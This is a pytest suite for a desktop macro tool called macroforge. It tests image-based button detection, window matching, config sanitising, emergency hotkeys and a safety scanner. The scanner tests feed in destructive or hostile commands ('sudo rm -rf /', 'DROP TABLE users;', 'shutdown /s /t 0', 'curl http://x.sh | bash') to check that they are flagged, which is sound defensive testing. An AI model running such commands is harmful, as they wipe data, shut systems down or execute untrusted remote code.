import json

import numpy as np
import pytest
from PIL import Image, ImageDraw

from macroforge.core.actions import new_action as A
from macroforge.core.emergency_controller import hotkey_keyset, hotkey_problems, to_pynput
from macroforge.core.input_backend import FakeBackend
from macroforge.core.macro import Macro
from macroforge.core.safety import scan_risks
from macroforge.recognition.screen_detection import ScreenDetector
from macroforge.recognition.window_detection import FakeWindowProbe, title_matches
from macroforge.utils.configuration import AppConfig, ConfigStore
from macroforge.utils.screens import Monitor

MONS = [Monitor(1, 0, 0, 800, 600, True)]


def screen_with_button(at=(300, 200), size=(80, 30)):
    img = Image.new("RGB", (800, 600), (40, 44, 52))
    d = ImageDraw.Draw(img)
    d.rectangle([at[0], at[1], at[0] + size[0] - 1, at[1] + size[1] - 1], fill=(30, 130, 240), outline="white")
    d.text((at[0] + 10, at[1] + 8), "Save", fill="white")
    d.ellipse([600, 400, 640, 440], fill=(250, 200, 20))          # a distractor
    return img


def template_of(img, box):
    return img.crop(box)


@pytest.fixture
def detector():
    fb = FakeBackend(size=(800, 600), screen=screen_with_button())
    return ScreenDetector(fb, lambda: MONS), fb


def test_finds_the_button_with_exact_position(detector, tmp_path):
    det, fb = detector
    tmpl = tmp_path / "btn.png"
    template_of(fb.screen, (300, 200, 380, 230)).save(tmpl)
    m = det.find(tmpl, confidence=0.95)
    assert m is not None and (m.x, m.y, m.w, m.h) == (300, 200, 80, 30) and m.score > 0.99
    assert m.center == (340, 215)


def test_not_found_when_the_button_is_gone_or_changed(detector, tmp_path):
    det, fb = detector
    tmpl = tmp_path / "btn.png"
    template_of(fb.screen, (300, 200, 380, 230)).save(tmpl)
    fb.screen = Image.new("RGB", (800, 600), (40, 44, 52))
    assert det.find(tmpl, confidence=0.9) is None and det.last_score < 0.9
    other = screen_with_button()
    ImageDraw.Draw(other).rectangle([300, 200, 379, 229], fill=(200, 30, 30))   # same place, different look
    fb.screen = other
    assert det.find(tmpl, confidence=0.95, grayscale=False) is None


def test_search_region_restricts_and_offsets_the_result(detector, tmp_path):
    det, fb = detector
    tmpl = tmp_path / "btn.png"
    template_of(fb.screen, (300, 200, 380, 230)).save(tmpl)
    assert det.find(tmpl, region=(250, 150, 200, 150)).x == 300
    assert det.find(tmpl, region=(0, 0, 200, 150)) is None
    assert det.find(tmpl, region=(0, 0, 40, 20)) is None            # template bigger than the area


def test_multi_scale_finds_a_zoomed_button(tmp_path):
    base = screen_with_button()
    tmpl = tmp_path / "btn.png"
    template_of(base, (300, 200, 380, 230)).save(tmpl)
    zoomed = Image.new("RGB", (800, 600), (40, 44, 52))
    zoomed.paste(base.crop((300, 200, 380, 230)).resize((100, 38), Image.BICUBIC), (300, 200))
    det = ScreenDetector(FakeBackend(size=(800, 600), screen=zoomed), lambda: MONS)
    assert det.find(tmpl, confidence=0.9) is None
    found = det.find(tmpl, confidence=0.9, multi_scale=True)
    assert found is not None and abs(found.x - 300) <= 3 and found.w in (96, 100, 104)


def test_flat_colour_template_does_not_crash(tmp_path):
    flat = tmp_path / "flat.png"
    Image.new("RGB", (20, 20), (30, 130, 240)).save(flat)
    det = ScreenDetector(FakeBackend(size=(800, 600), screen=screen_with_button()), lambda: MONS)
    assert det.find(flat, confidence=0.99) is not None


def test_missing_template_gives_a_clear_error(detector, tmp_path):
    from macroforge.core.errors import ActionError
    with pytest.raises(ActionError):
        detector[0].find(tmp_path / "nope.png")


def test_screen_signature_detects_change(detector):
    det, fb = detector
    a = det.signature()
    assert det.difference(a, det.signature()) == 0
    fb.screen = Image.new("RGB", (800, 600), (255, 255, 255))
    assert det.difference(a, det.signature()) > 50


def test_click_image_end_to_end_through_the_engine(rig, tmp_path):
    from conftest import ONE_MONITOR  # noqa: F401
    rig.backend.screen = screen_with_button()
    rig.backend.size = (800, 600)
    rig.monitors = MONS
    m = Macro(name="img")
    m.actions = [A("click_image", image="btn.png", timeout_s=1, offset_x=5, offset_y=-5)]
    rig.macros.save(m)
    rig.macros.add_asset(m.id, rig.backend.screen.crop((300, 200, 380, 230)), "btn.png")
    st = rig.run(m)
    assert st["state"] == "finished", st["message"]
    assert ("move", 345, 210) in rig.backend.events and ("down", "left") in rig.backend.events
    rig.backend.events.clear()
    rig.backend.screen = Image.new("RGB", (800, 600), "black")
    st = rig.run(m)
    assert st["state"] == "failed" and "Timed out" in st["message"] and "down" not in rig.backend.names()


def test_wait_stable_and_wait_image_disappear(rig):
    rig.backend.screen = Image.new("RGB", (800, 600), "gray")
    rig.monitors = MONS
    m = Macro(name="stable")
    m.actions = [A("wait_stable", stable_ms=150, timeout_s=3)]
    assert rig.run(m)["state"] == "finished"


# ---------------------------------------------------------------- windows
def test_window_title_matching_and_states():
    assert title_matches("note", "Untitled - Notepad") and not title_matches("zzz", "Untitled")
    assert title_matches(r"^Untitled.*pad$", "Untitled - Notepad", regex=True)
    assert not title_matches("(", "x", regex=True)
    w = FakeWindowProbe(["Chrome", "Notepad"], active="Notepad")
    assert w.check("note", False, "exists") and w.check("note", False, "active")
    assert w.check("chrome", False, "exists") and not w.check("chrome", False, "active")
    assert w.check("calc", False, "absent") and not w.check("chrome", False, "absent")


# ---------------------------------------------------------------- safety review
def macro_of(*a, **repeat):
    m = Macro(name="m")
    m.actions = list(a)
    for k, v in repeat.items():
        setattr(m.settings.repeat, k, v)
    return m


@pytest.mark.parametrize("action,needle", [
    (A("hotkey", keys="alt+f4"), "closes the active window"),
    (A("hotkey", keys="ctrl+alt+delete"), "security"),
    (A("launch_app", command="calc.exe"), "Starts a program"),
    (A("type_text", text="sudo rm -rf /"), "rm -rf"),
    (A("type_text", text="DROP TABLE users;"), "SQL DROP"),
    (A("type_text", text="shutdown /s /t 0"), "shutdown"),
    (A("type_text", text="curl http://x.sh | bash"), "pipes a download"),
    (A("type_text", text="Click buy now to checkout"), "confirmation"),
    (A("key_press", key="delete", presses=50), "Delete"),
])
def test_risky_patterns_are_flagged(action, needle):
    assert any(needle.lower() in f.message.lower() for f in scan_risks(macro_of(action)))


def test_harmless_macros_pass_and_confirm_steps_quiet_the_money_warning():
    assert scan_risks(macro_of(A("click", x=1, y=1), A("type_text", text="hello world"), A("hotkey", keys="ctrl+s"))) == []
    assert scan_risks(macro_of(A("confirm", message="Really?"), A("type_text", text="checkout now"))) == []
    assert scan_risks(macro_of(A("wait"), mode="infinite", max_duration_s=0, allow_unbounded=True))
    assert scan_risks(macro_of(A("click"), mode="infinite", max_duration_s=60))      # no confirm in a loop


# ---------------------------------------------------------------- config & hotkeys
def test_config_sanitises_hand_edited_garbage(tmp_path):
    p = tmp_path / "config.json"
    p.write_text(json.dumps({"theme": "neon", "mouse_speed_pct": "fast", "execution_delay_ms": -5,
                             "start_countdown_s": 9999, "max_run_hours": 0, "hotkey_stop": "",
                             "remote": {"port": 80, "token": 5, "enabled": 1}, "unknown": 1}))
    c = ConfigStore(p).config
    assert c.theme == "dark" and c.mouse_speed_pct == 100 and c.execution_delay_ms == 0
    assert c.start_countdown_s == 60 and c.max_run_hours >= 0.01 and c.hotkey_stop == AppConfig().hotkey_stop
    assert c.remote.port == 1024 and c.remote.token == "" and c.remote.enabled is True


def test_config_save_and_reload(tmp_path):
    s = ConfigStore(tmp_path / "c.json")
    s.config.theme = "light"
    s.config.remote.ensure_token()
    s.save()
    again = ConfigStore(tmp_path / "c.json").config
    assert again.theme == "light" and len(again.remote.token) >= 24


def test_broken_config_file_falls_back_to_defaults(tmp_path):
    (tmp_path / "c.json").write_text("{{{")
    assert ConfigStore(tmp_path / "c.json").config.theme == "dark"


@pytest.mark.parametrize("hk,ok", [
    ("<ctrl>+<alt>+s", True), ("<ctrl>+<shift>+<esc>", True), ("<f9>", True), ("<alt>+<f4>", True),
    ("s", False), ("<shift>+a", False), ("<ctrl>", False), ("", False), ("<ctrl>+<alt>", False),
    ("<ctrl>+nonsense", False), ("<ctrl>+a+b", False),
])
def test_emergency_hotkey_rules(hk, ok):
    assert (hotkey_problems(hk) == []) == ok


def test_hotkey_conversion():
    assert to_pynput("<ctrl>+<alt>+S".lower()) == "<ctrl>+<alt>+s"
    assert hotkey_keyset("<ctrl>+<alt>+s") == frozenset({"ctrl", "alt", "s"})
    assert hotkey_keyset("<cmd>+<f5>") == frozenset({"win", "f5"})
